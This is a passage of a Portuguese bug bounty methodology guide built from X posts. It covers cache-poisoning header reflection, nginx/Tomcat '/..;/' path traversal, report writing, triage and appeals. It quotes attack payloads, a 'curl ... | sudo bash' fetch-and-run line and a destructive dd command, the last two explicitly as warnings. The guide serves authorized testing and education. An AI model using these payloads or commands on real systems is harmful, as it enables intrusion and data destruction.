*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 318. No cache poisoning, colha os headers da resposta e reenvie-os no pedido — o que refletiu pode ser chave não nomeada

**Categoria:** Uploads, cache, CORS e outros vetores

**Princípio e por que importa.** A pista do unkeyed header às vezes já está na resposta. Reciclar esses nomes no pedido seguinte é mais barato do que uma wordlist genérica de headers. A 088 cobre unkeyed headers em geral; a 248 pede cache-buster. Esta é a heurística de colheita a partir da própria resposta.

**Quando se aplica.** Em apps atrás de CDN/proxy, depois de um request normal autenticado na sua conta.

**Como validar em alvo autorizado ou laboratório.** 1) Salve os response headers. 2) Reenvie cada nome como request header com um canário único e cache-buster (248). 3) Veja reflexão no corpo ou em header. 4) Não envenene o objeto de outros usuários.

**Exemplo hipotético.** Hipótese: X-User aparece na resposta. Enviado no pedido seguinte com um canário, o HTML da sua URL com cb=seu-id reflete o canário.

**Evidência e critério de sucesso.** A resposta original, o pedido com o header reciclado e a reflexão na URL com cache-buster.

**Armadilha e falso positivo.** Reflexão sem cache compartilhado é só header injection na sua sessão, não poisoning.

**Fonte no X.** [@therceman — 31/08/2023 — post](https://x.com/therceman/status/1697175483962544599)

*Resumo fiel do post:* @therceman: ao testar cache poisoning, anote todos os response headers, use-os como request headers e veja se refletem na página. Exemplo: a resposta traz X-User: john e o corpo 'Hello, john'; o pedido com X-User: <img> vira 'Hello, <img>'.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 332. nginx na frente do Tomcat: /..;/ no path pode atravessar o mapeamento do proxy e cair noutro contexto

**Categoria:** Uploads, cache, CORS e outros vetores

**Princípio e por que importa.** O ';' é especial no Tomcat (path parameters). O nginx pode não tratar /..;/ como '..', e o Tomcat normaliza depois. O recurso que o proxy achava atrás de /image/ vira um irmão /hidden. Distinto de traversal clássico em upload (074) e de 269 (parser de URL): o desacordo é nginx versus Tomcat no token ;.

**Quando se aplica.** Em stacks com nginx (ou similar) terminando TLS à frente de Tomcat/Jetty, especialmente sob prefixos /image/, /static/, /app/.

**Como validar em alvo autorizado ou laboratório.** 1) Identifique um prefixo mapeado. 2) Peça prefixo/..;/um-path-in-scope que você já conhece (por exemplo o próprio login). 3) Compare se o backend serviu o recurso 'irmão'. 4) Não use isso para ler /etc/passwd; fique em paths do aplicativo autorizado.

**Exemplo hipotético.** Hipótese: /static/..;/admin/dashboard, autenticado na sua conta, devolve o dashboard que o nginx não publica em /static/.

**Evidência e critério de sucesso.** O path enviado, o que o proxy deveria servir e o corpo que prova o outro contexto.

**Armadilha e falso positivo.** Nem todo ';' é esse bug. Um 404 é o caso comum.

**Fonte no X.** [@therceman — 31/05/2022 — post](https://x.com/therceman/status/1531736205569712129)

*Resumo fiel do post:* @therceman descreve path traversal de Tomcat via mapeamento de reverse proxy nginx usando o payload /..;/. Exemplo: image/..;/hidden. Fluxo: nginx recebe image/..;/hidden, Tomcat vê image/../hidden, o path final é hidden.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Evidência, relatório e triagem

### 341. CVSS já é criticado; a metodologia de risco da OWASP, no relato do autor, pune o uso de Burp — conheça o sistema que o programa realmente usa

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** A nota que o programa aplica pode não ser CVSS. Se a tabela deles (VRT, rubrica própria, OWASP RR) trata 'precisa de intercepting proxy' como fator que reduz facilidade, o seu P1 vira P3 sem o bug ter mudado. Liga-se à 371 (tabela do programa versus VRT) e à 247 (severity ≠ priority). Aqui o alerta concreto é: um sistema de rating pode penalizar o uso de ferramenta padrão de hunter.

**Quando se aplica.** Ao classificar o relatório e ao recorrer de um downgrade.

**Como validar em alvo autorizado ou laboratório.** 1) Leia qual sistema o programa declara. 2) Não discuta só 'CVSS 9.8' se eles usam outra rubrica. 3) No texto, explique precondições com honestidade (precisa de Burp? precisa de XSS prévio?). 4) Se o downgrade citar 'ataque complexo porque usou proxy', aponte que o usuário vítima não precisa do Burp — você precisou para achar.

**Exemplo hipotético.** Hipótese: o IDOR é um GET autenticado. Você usou o Burp para trocar o ID; a vítima só precisaria da URL. A rubrica que pune 'uso de Burp' está medindo o hunter, não o atacante.

**Evidência e critério de sucesso.** A rubrica citada e a distinção hunter-versus-atacante no texto.

**Armadilha e falso positivo.** O post é opinião do autor sobre OWASP RR, não um cálculo oficial. Não invente os pesos da metodologia.

**Fonte no X.** [@Rhynorater — 06/05/2022 — post](https://x.com/Rhynorater/status/1522684818110226437)

*Resumo fiel do post:* @Rhynorater: CVSS leva muita crítica, mas na opinião dele a OWASP Risk Rating Methodology é bem pior. Se o bug exige que você use o Burp Suite, você perde muitos pontos na severidade. 'Nuts.'

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 342. Se o ativo está in-scope e o time mudou código por causa do seu relatório, pagar pelo menos um low é a regra geral que o autor defende

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** O sinal mais honesto de que havia um problema é o patch. 'Informational' depois de um deploy que existe por causa do seu report é uma contradição que vale apontar com educação, citando a policy. Não é técnica de exploração; é expectativa de processo, útil na mediação. Distinto de 247 (priority) e de 233 (decisões do cliente).

**Quando se aplica.** Quando o programa confirma o fix ou você vê o patch, mas a resolução vem sem bounty (N/A, informative).

**Como validar em alvo autorizado ou laboratório.** 1) Documente a mudança (changelog, comentário da triagem, comportamento antes/depois). 2) Cite o trecho da política sobre ativos in-scope. 3) Peça revisão pelo canal oficial (397), sem acusar má-fé no primeiro tom. 4) Aceite que fatores extras (known issue, duplicata) podem existir, como o próprio autor ressalva.

**Exemplo hipotético.** Hipótese: você reportou um IDOR; duas semanas depois o endpoint passou a 403 e o ticket fechou como informative. Você pergunta, com os diffs de comportamento, se o low mínimo se aplica.

**Evidência e critério de sucesso.** O antes/depois e a mensagem educada no canal certo.

**Armadilha e falso positivo.** Nem todo patch prova que o programa concordou com a severidade que você queria. Não invente um valor de bounty.

**Fonte no X.** [@Rhynorater — 18/08/2022 — post](https://x.com/Rhynorater/status/1560296865320640512)

*Resumo fiel do post:* @Rhynorater, num fio sobre pagamento: se o ativo está in-scope e você faz uma mudança com base no relatório (isto é, paga devs para corrigir), considera que o programa engana os hunters ao não pagar pelo menos um low. Pode haver fatores extras na política, mas essa seria a regra geral.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 347. Relatórios demoram ou caem não só pelo bug fraco, mas pelo texto pouco claro — um playbook de seis pontos cabe num relatório que a triagem consegue ler

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** Clareza é uma habilidade de bounty tão real quanto achar o sink. O playbook do post é operacional e verificável no seu próprio rascunho. A 095/097 falam de título e impacto; a 228 pede vídeo do PoC antes do texto. Esta junta uma estrutura completa de seis itens, visível no tweet (não extraída de curso pago).

**Quando se aplica.** Antes de clicar em Submit, sempre.

**Como validar em alvo autorizado ou laboratório.** 1) Releia o rascunho contra os seis itens. 2) Corte padding e 'ensaio de CVSS'. 3) Redija evidência sensível. 4) Se o fluxo for longo, anexe o vídeo curto (228).

**Exemplo hipotético.** Hipótese: o título vira 'IDOR em GET /invoices/{id} permite ler faturas de outro workspace' e cada passo tem um request, em vez de 'bug found' + um HAR de 80 requests.

**Evidência e critério de sucesso.** O relatório final cabe numa leitura de poucos minutos e o triager reproduz sem perguntar o básico.

**Armadilha e falso positivo.** O post também promove um bundle; usamos só o playbook visível no texto.

**Fonte no X.** [@theXSSrat — 19/10/2026 — post](https://x.com/theXSSrat/status/2112081517094596857)

*Resumo fiel do post:* @theXSSrat: a maior parte dos reports é triada mais devagar (ou rejeitada) não porque o bug é fraco, mas porque o relatório é pouco claro. Playbook: (1) título com classe e impacto, não só 'bug found'; (2) passos numerados, exatos, sem buracos, assumindo que o triager nunca viu o app; (3) um par request/response por passo, não um muro de tráfego; (4) seção de impacto dizendo o que o atacante ganha; (5) correção sugerida, nem que seja uma linha; (6) gravação curta se o fluxo tiver mais de três passos. Triagers leem centenas por semana.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 349. Triagem não é 'hacking divertido': é cota, estado final rápido e próximo ticket — escreva para quem está nessa fila

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** O leitor do seu relatório está otimizando throughput. Ambiguidade, HAR enorme e título inflado (237) custam a cota dele e a sua reputação. Empatia operacional que explica por que o playbook da 347 existe. Distinto de 233 (decisões do cliente versus triager).

**Quando se aplica.** Ao redigir e ao cobrar um update: assume-se fila, não má-fé imediata.

**Como validar em alvo autorizado ou laboratório.** 1) Entregue um caminho reproduzível na primeira versão (347). 2) Se pedir revisão, aponte o passo exato, não 'vocês não leram'. 3) Um stint mental de triagem (350) ajuda a calibrar o tom.

**Exemplo hipotético.** Hipótese: em vez de 'por que isso ainda está untriaged??', você envia: 'passo 3 agora devolve 403; anexo o raw atualizado'.

**Evidência e critério de sucesso.** Uma conversa objetiva no ticket.

**Armadilha e falso positivo.** Cota da triagem não desculpa erro factual. Se o bug foi mal classificado, use o canal de apelo (397) com evidência.

**Fonte no X.** [@InsiderPhD — 22/11/2023 — post](https://x.com/InsiderPhD/status/1727458982799790513)

*Resumo fiel do post:* @InsiderPhD: triagem não é hacking divertido; é cumprir uma cota de vulnerabilidades o mais rápido possível, marcar as coisas num estado final e seguir para a próxima. A maior parte dos hunters se entediaria só fazendo triagem.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 350. Todo mundo deveria passar uma temporada em triagem antes de apelar submissões — o outro lado muda o que você considera 'óbvio'

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** Apelar sem ter visto cem reports ruins calibra mal o que é ruído. Quem já triou reconhece quando o próprio texto parece aqueles cem. É o complemento normativo da 349: não só entender a fila, mas treinar o olho nela antes do apelo.

**Quando se aplica.** Antes de abrir uma disputa formal, e como exercício de carreira (ler reports públicos divulgados ajuda se você não pode 'fazer triagem' de verdade).

**Como validar em alvo autorizado ou laboratório.** 1) Leia uma dezena de reports divulgados do mesmo programa ou classe. 2) Reescreva o seu como se você fosse o primeiro leitor cansado. 3) Só então apelé, se ainda fizer sentido.

**Exemplo hipotético.** Hipótese: depois de ler três N/A públicos por falta de impacto, você percebe que o seu XSS self não descreveu cadeia (343) e o apelo seria cedo.

**Evidência e critério de sucesso.** A revisão que você fez no próprio texto antes do apelo.

**Armadilha e falso positivo.** O post é uma provocação de processo, não uma regra das plataformas.

**Fonte no X.** [@InsiderPhD — 01/07/2024 — post](https://x.com/InsiderPhD/status/1807884986382799208)

*Resumo fiel do post:* @InsiderPhD: todos deveriam fazer um período em triagem antes de poder apelar submissões.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 351. Problema com um relatório não se resolve em DM no X para o CTO: use o canal oficial, que tem rastros e SLA

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** Canais sociais não geram ticket. Mediação, mudança de estado e pagamento passam por endereços e botões que existem para isso. A 397 detalha apelo com submission ID na Intigriti. Esta é a tese geral: não usar DM aleatório; usar o suporte documentado.

**Quando se aplica.** Quando um relatório parece preso, mal rotulado (400) ou com pagamento ausente (342).

**Como validar em alvo autorizado ou laboratório.** 1) Ache na central de ajuda o e-mail/botão de suporte. 2) Inclua o ID do submission, nunca credenciais. 3) Não publique o caso em menções públicas enquanto o canal oficial estiver aberto.

**Exemplo hipotético.** Hipótese: um ticket sumiu de 'triaged' para 'N/A' sem comentário. Você escreve para o suporte oficial com o ID, em vez de mencionar o CEO no X.

**Evidência e critério de sucesso.** O número do ticket de suporte e a resposta no canal certo.

**Armadilha e falso positivo.** Cada plataforma tem o seu endereço; o @bugcrowd.com do post vale para aquele contexto, não para todas.

**Fonte no X.** [@InsiderPhD — 11/11/2022 — post](https://x.com/InsiderPhD/status/1591041260084953090)

*Resumo fiel do post:* @InsiderPhD, numa discussão sobre Bugcrowd: é injusto culpar a plataforma quando o processo correto não foi usado — o CTO não é a equipe de triagem; reportar problemas em DMs no Twitter fica à mercê de alguém ler, sem SLA; a documentação indica support@bugcrowd.com como via.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 352. Civilidade no ticket não é etiqueta vazia: clientes ajudam menos quando o hunter é abusivo

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** O tom do hunter vira anexo invisível do relatório. Insultar o triager ou o cliente reduz a vontade de gastar o crédito político de uma revisão. Consequência prática, não sermão. Distinto de 349 (cota) porque aqui o custo é relacional e recai sobre o próprio caso.

**Quando se aplica.** Em qualquer comentário de follow-up, especialmente após um N/A ou duplicata.

**Como validar em alvo autorizado ou laboratório.** 1) Separe o fato (passo X está errado) da acusação (vocês estão me roubando). 2) Se já escreveu algo agressivo, peça desculpas objetivas e reformule o argumento técnico. 3) Deixe o canal oficial (351) trabalhar.

**Exemplo hipotético.** Hipótese: em vez de 'triager incompetente', você escreve os três requests que mostram o IDOR e pede revisão da severidade com base na tabela do programa (371).

**Evidência e critério de sucesso.** Um fio educado e, quando possível, a revisão que ele destravou.

**Armadilha e falso positivo.** Civilidade não exige aceitar erro calado. Exige o tom com o qual o argumento técnico sobrevive.

**Fonte no X.** [@InsiderPhD — 12/05/2022 — post](https://x.com/InsiderPhD/status/1524664884352503808)

*Resumo fiel do post:* @InsiderPhD: ser civil é uma boa dica; quando estava numa plataforma, precisava escrever notas em nome das pessoas do tipo 'embora não endossemos o comportamento, seria possível revisar por causa de X'. Clientes ficam bem menos dispostos a ajudar quando alguém foi abusivo.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 371. Se o programa publica tabela própria de severidade, cite-a — a VRT da plataforma pode não ser a regra que o cliente paga

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** Há dois documentos em jogo (taxonomia da plataforma e rubrica do cliente). Classificar só pela VRT quando a policy manda outra tabela gera ida e volta. A 341 avisou que o sistema de rating importa. Esta é a situação concreta: VRT versus tabela do programa, narrada pelo hunter.

**Quando se aplica.** Ao escolher a severidade no envio e ao recorrer de um downgrade.

**Como validar em alvo autorizado ou laboratório.** 1) Leia a policy: existe tabela própria? 2) No relatório, cite o item dessa tabela (não só 'P1 porque eu acho'). 3) Se a triagem usar só a VRT, aponte educadamente o parágrafo da policy no canal oficial (351).

**Exemplo hipotético.** Hipótese: a policy diz que IDOR de PII é P1; a VRT classificaria P2. Você já escreve 'conforme a tabela do programa, seção X'.

**Evidência e critério de sucesso.** O recorte da policy e a classificação pedida.

**Armadilha e falso positivo.** O tom do tweet é de desabafo. No ticket, o fato (dois documentos) basta; acusar a triagem de não ler só exige a 352.

**Fonte no X.** [@Harshva97597668 — 05/11/2026 — post](https://x.com/Harshva97597668/status/2118182155016892861)

*Resumo fiel do post:* @Harshva97597668 relata: os triagers da Bugcrowd, na visão dele, não leem a policy; o programa usa tabela própria de severidade, não a VRT; os triagers rebaixam P1 para P2/P3 pela VRT e avisam para não marcar P1; depois o time do programa devolve P1 e paga P1.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 389. A VRT da Bugcrowd é aberta e comunitária: se a taxonomia não descreve o seu caso, você pode propor mudança — além de citar a tabela do programa

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** Taxonomias atrasam em relação a classes novas (e a tabelas de cliente, 371). Contribuir com um issue/PR bem fundamentado é um caminho estrutural, distinto de brigar num ticket isolado. Não substitui citar a policy do programa no relatório (371). Complementa: se o gap é da VRT em si, existe um repositório para isso.

**Quando se aplica.** Quando vários tickets seus (ou da comunidade) são mal enquadrados pela mesma linha da VRT.

**Como validar em alvo autorizado ou laboratório.** 1) Leia a linha atual da VRT. 2) Abra o repo indicado no post. 3) Proponha a mudança com exemplos públicos, sem dados de clientes. 4) No ticket específico, continue citando a policy daquele programa.

**Exemplo hipotético.** Hipótese: uma classe nova de abuso de API de IA não tem linha clara na VRT. Você descreve o gap no GitHub e, no report, ancora na tabela do cliente.

**Evidência e critério de sucesso.** O link da discussão na VRT, se você realmente contribuir; senão, apenas o reconhecimento de que o canal existe.

**Armadilha e falso positivo.** PR na VRT não altera um ticket já fechado. São relógios diferentes.

**Fonte no X.** [@Bugcrowd — 17/07/2025 — post](https://x.com/Bugcrowd/status/1945891737190138305)

*Resumo fiel do post:* @Bugcrowd: quer influenciar como vulnerabilidades são priorizadas na plataforma? A Vulnerability Rating Taxonomy é open-source e comunitária. O post aponta o GitHub e o fluxo de contribuição.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 393. Duplicata significa que você achou algo válido — o desânimo é sobre a fila, não sobre a sua leitura do alvo

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** A 229 pede para retestar duplicatas (cadeia, endpoint irmão). Esta trata o significado emocional e epistemológico: a classe existia, a sua hipótese estava certa, só o relógio não. Não é a 229 de novo. É a calibração após o carimbo 'duplicate', para não abandonar o método (300).

**Quando se aplica.** No comentário de fechamento 'duplicate' de um report seu.

**Como validar em alvo autorizado ou laboratório.** 1) Leia o original se for visível. 2) Pergunte o que você ainda pode encadear (229, 360). 3) Anote a hipótese como validada nas notas (348). 4) Não discuta o timestamp no tom da 352.

**Exemplo hipotético.** Hipótese: seu IDOR deu duplicata do report #123. Você verifica se o export CSV — que o original não cita — ainda está aberto.

**Evidência e critério de sucesso.** A nota 'hipótese válida, outro hunter chegou antes' e o próximo teste, se houver.

**Armadilha e falso positivo.** Nem toda duplicata torna o original visível. Não pressione por detalhes que a plataforma não pode dar.

**Fonte no X.** [@Hacker0x01 — 16/09/2019 — post](https://x.com/Hacker0x01/status/1173698467803254784)

*Resumo fiel do post:* @Hacker0x01 responde a um hunter: o melhor de uma duplicata é que você encontrou algo válido. Tente não se desencorajar demais; continue aprendendo e caçando.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 397. Para apelar uma submissão, use o fluxo oficial com o ID do report — não uma menção solta no X

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** Apelo sem ID é ticket órfão. O artigo complementar detalha o fluxo; o tweet já sustenta o essencial: canal oficial + identificador do submission. A 351 deu a tese geral (não DM no CTO). Esta nomeia o ID e o recurso de apelo, com fonte complementar explícita.

**Quando se aplica.** Quando você discorda de N/A, duplicata mal rotulada (400) ou severidade, depois de ter tentado o comentário no próprio report.

**Como validar em alvo autorizado ou laboratório.** 1) Reúna o ID e o argumento técnico (347, 371). 2) Use o botão/artigo de apelo ou o suporte oficial. 3) Não discuta o caso em público enquanto o apelo corre.

**Exemplo hipotético.** Hipótese: o report #12345 foi N/A por 'sem impacto'; você envia o ID e os três requests que mostram a leitura cruzada entre as suas contas.

**Evidência e critério de sucesso.** O número do apelo/suporte e o texto objetivo.

**Armadilha e falso positivo.** O artigo ligado pode ter prazos e critérios; se você não o abrir, não invente esses prazos.

**Fonte no X.** [@intigriti — 02/11/2026 — post](https://x.com/intigriti/status/2117231386625229299)

*Resumo fiel do post:* @intigriti pede, numa dúvida sobre um caso, que o hunter envie DM a eles ou procure o time de suporte com o submission ID, e aponta um artigo sobre como apelar uma submissão.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 400. Se o ticket fechou como out-of-scope mas era duplicata (ou o contrário), peça a correção do rótulo — o estado fica no seu histórico

**Categoria:** Evidência, relatório e triagem

**Princípio e por que importa.** OOS e duplicate contam histórias diferentes no seu perfil (e na cabeça da próxima triagem). Um rótulo errado distorce reputação e estatística. Pedir correção factual não é discutir severidade. A 393 trata do significado de uma duplicata verdadeira. Esta trata do rótulo trocado, com um exemplo real de correção OOS→duplicate.

**Quando se aplica.** Quando o comentário da triagem admite um fato (já existia report, estava in-scope) que o estado oficial contradiz.

**Como validar em alvo autorizado ou laboratório.** 1) Aponte a contradição com educação (352), no report e, se preciso, no suporte com ID (397). 2) Peça a mudança de estado, não um bounty se a duplicata for genuína. 3) Aceite a resposta documentada.

**Exemplo hipotético.** Hipótese: o fechamento diz OOS, mas o comentário cita o report #1000 original no mesmo endpoint. Você pede para marcar duplicate.

**Evidência e critério de sucesso.** O comentário contraditório e o pedido de correção.

**Armadilha e falso positivo.** Corrigir rótulo não reabre pagamento automaticamente — e não deve ser vendido como se reabrisse.

**Fonte no X.** [@securinti — 24/11/2021 — post](https://x.com/securinti/status/1463430850557759488)

*Resumo fiel do post:* @securinti, respondendo a um hunter na Intigriti: analisou o caso e era de fato uma duplicata (quem reportou primeiro foi recompensado). A triagem daria mais informação no report e eles mudariam o status de OOS para refletir melhor a situação.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Produtividade, automação segura e IA

### 326. Não execute dica de uma linha que você não entende — inclusive as que parecem 'preparar a máquina'

**Categoria:** Produtividade, automação segura e IA

**Princípio e por que importa.** O feed mistura teses reais e iscas (comandos destrutivos, curl em scripts opacos, 'bypass' genérico). Rodar antes de ler é um risco operacional tão concreto quanto um payload mal apontado. Metodologia de higiene: validar a dica, não o alvo. Distinto da 300 (seca de achados) e da 241 (não colar achado de IA sem contexto do app).

**Quando se aplica.** Sempre que um tweet, gist ou 'tip thread' pedir para colar um comando no seu terminal ou no Burp.

**Como validar em alvo autorizado ou laboratório.** 1) Traduza o comando (o que lê, o que escreve, contra quem). 2) Se apaga disco, manda credencial ou varre a internet, descarte. 3) Reproduza só o fragmento que você entendeu, no laboratório.

**Exemplo hipotético.** Hipótese: um post sugere `curl ... | sudo bash` para 'instalar wordlists'. Você lê o script numa sandbox antes de qualquer pipe.

**Evidência e critério de sucesso.** A decisão registrada (executei X, não executei Y) vale mais do que um print do comando alheio.

**Armadilha e falso positivo.** O exemplo com dd é uma anti-dica explícita do autor — não é procedimento.

**Fonte no X.** [@therceman — 29/01/2023 — post](https://x.com/therceman/status/1619689011701850113)

*Resumo fiel do post:* @therceman, reagindo a um meme da Intigriti sobre dicas falsas virais: não confie em todas as dicas, sobretudo one-liners que você não entende. Exemplifica com um 'tip' que roda dd contra /dev/sda e pede explicitamente para não tentar.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 369. Burnout no bounty costuma ser desequilíbrio de autonomia, maestria e propósito — não só 'falta de luck'

**Categoria:** Produtividade, automação segura e IA

**Princípio e por que importa.** A 020 e a 338 falam de escolha de alvo; esta fala da saúde da prática ao longo do tempo, com três eixos nomeados no post. Metodologia de carreira sustentada em texto (não só no card).

**Quando se aplica.** Quando você está trocando de programa toda noite, ou quando o único métrico é o valor do último payout.

**Como validar em alvo autorizado ou laboratório.** 1) Marque os três eixos: você escolhe o como? você vê progresso? você sabe por quê? 2) Ajuste um alvo ou uma meta de aprendizado, não só a meta de dinheiro. 3) Isso não substitui pausa real se houver exaustão clínica.

**Exemplo hipotético.** Hipótese: você só corre atrás de duplicar o payout do mês e abandonou o estudo de auth. Recolocar uma meta de 'entender um fluxo OAuth por semana' restaura o eixo de maestria.

**Evidência e critério de sucesso.** Uma meta sua escrita, não um número inventado de bounty.

**Armadilha e falso positivo.** O post tem card/imagem extra; usamos o texto visível dos três motivadores.

**Fonte no X.** [@Bugcrowd — 02/05/2025 — post](https://x.com/Bugcrowd/status/1918365435709243718)

*Resumo fiel do post:* @Bugcrowd: se você está em burnout, é provável que os motivadores centrais estejam desequilibrados. Os três: (1) Autonomy — hackear nos seus termos; o bounty dá liberdade, mas seguir a metodologia rígida de outra pessoa ou ficar preso a escopo estreito faz a autonomia sumir; escolha alvos que permitam o seu jeito. (2) Mastery — sentir-se melhorar (primeiro XSS, recon mais eficiente, entender auth); acompanhe com metas SMART. (3) Purpose — contribuir com algo maior do que o dinheiro; o dinheiro some, o propósito permanece.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 372. Vale aprender Bash — e uma linguagem como JavaScript/Node — para automação de recon e para PoCs client-side

**Categoria:** Produtividade, automação segura e IA

**Princípio e por que importa.** PoC de DOM XSS, de postMessage e de prototype pollution nasce mais fácil se você escreve JS. Loops de recon honesto nascem mais fáceis se você escreve shell com throttle (267). A imagem comparativa não foi transcrita. A tese visível é: invista nas linguagens que o alvo e o seu fluxo realmente usam.

**Quando se aplica.** Quando você depende só da UI de ferramentas e trava em um sink client-side.

**Como validar em alvo autorizado ou laboratório.** 1) Escolha um sink da semana e escreva o PoC à mão em JS, no laboratório. 2) Automatize um único passo de recon com delay. 3) Não transforme o aprendizado em scan massivo.

**Exemplo hipotético.** Hipótese: você reproduz o listener da 322 com uma página local em JS em vez de procurar um 'payload pronto'.

**Evidência e critério de sucesso.** Um PoC seu, escrito por você, contra o seu lab.

**Armadilha e falso positivo.** Lista de linguagens da imagem não entra nesta ficha.

**Fonte no X.** [@therceman — 14/01/2023 — post](https://x.com/therceman/status/1614155478027599872)

*Resumo fiel do post:* @therceman: vale a pena aprender Bash e linguagens de scripting mais avançadas para automação de recon e criação de PoC. JavaScript (NodeJS) é um bom exemplo: ajuda a achar bugs client-side e serve para automação/scripts/PoCs. Há comparação de linguagens na imagem.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Índice de fontes deste volume

- **301.** [@therceman — 23/09/2023 — post](https://x.com/therceman/status/1705697716414648535) — 23/09/2023 18:36 (America/Fortaleza)
- **302.** [@therceman — 21/09/2023 — post](https://x.com/therceman/status/1704903422040785392) — 21/09/2023 14:00 (America/Fortaleza)
- **303.** [@therceman — 21/09/2023 — post](https://x.com/therceman/status/1704818036773937393) — 21/09/2023 08:21 (America/Fortaleza)
- **304.** [@therceman — 19/09/2023 — post](https://x.com/therceman/status/1704186358229516339) — 19/09/2023 14:31 (America/Fortaleza)
- **305.** [@therceman — 18/09/2023 — post](https://x.com/therceman/status/1703853351396348150) — 18/09/2023 16:27 (America/Fortaleza)
- **306.** [@therceman — 14/09/2023 — post](https://x.com/therceman/status/1702393044400742794) — 14/09/2023 15:45 (America/Fortaleza)
- **307.** [@therceman — 13/09/2023 — post](https://x.com/therceman/status/1702023350480970172) — 13/09/2023 15:16 (America/Fortaleza)
- **308.** [@therceman — 13/09/2023 — post](https://x.com/therceman/status/1702021456048103827) — 13/09/2023 15:08 (America/Fortaleza)
- **309.** [@therceman — 12/09/2023 — post](https://x.com/therceman/status/1701658029928694235) — 12/09/2023 15:04 (America/Fortaleza)
- **310.** [@therceman — 11/09/2023 — post](https://x.com/therceman/status/1701244901097148525) — 11/09/2023 11:42 (America/Fortaleza)
- **311.** [@therceman — 11/09/2023 — post](https://x.com/therceman/status/1701238484474683613) — 11/09/2023 11:17 (America/Fortaleza)
- **312.** [@therceman — 10/09/2023 — post](https://x.com/therceman/status/1700934015929270595) — 10/09/2023 15:07 (America/Fortaleza)
- **313.** [@therceman — 09/09/2023 — post](https://x.com/therceman/status/1700582013999235288) — 09/09/2023 15:48 (America/Fortaleza)
- **314.** [@therceman — 09/09/2023 — post](https://x.com/therceman/status/1700488307400966414) — 09/09/2023 09:36 (America/Fortaleza)
- **315.** [@therceman — 08/09/2023 — post](https://x.com/therceman/status/1700234645768433876) — 08/09/2023 16:48 (America/Fortaleza)
- **316.** [@therceman — 07/09/2023 — post](https://x.com/therceman/status/1699836288822833534) — 07/09/2023 14:25 (America/Fortaleza)
- **317.** [@therceman — 06/09/2023 — post](https://x.com/therceman/status/1699490743792857461) — 06/09/2023 15:32 (America/Fortaleza)
- **318.** [@therceman — 31/08/2023 — post](https://x.com/therceman/status/1697175483962544599) — 31/08/2023 06:12 (America/Fortaleza)
- **319.** [@therceman — 29/07/2023 — post](https://x.com/therceman/status/1685323705298075648) — 29/07/2023 13:17 (America/Fortaleza)
- **320.** [@therceman — 15/06/2023 — post](https://x.com/therceman/status/1669416849560223755) — 15/06/2023 15:49 (America/Fortaleza)
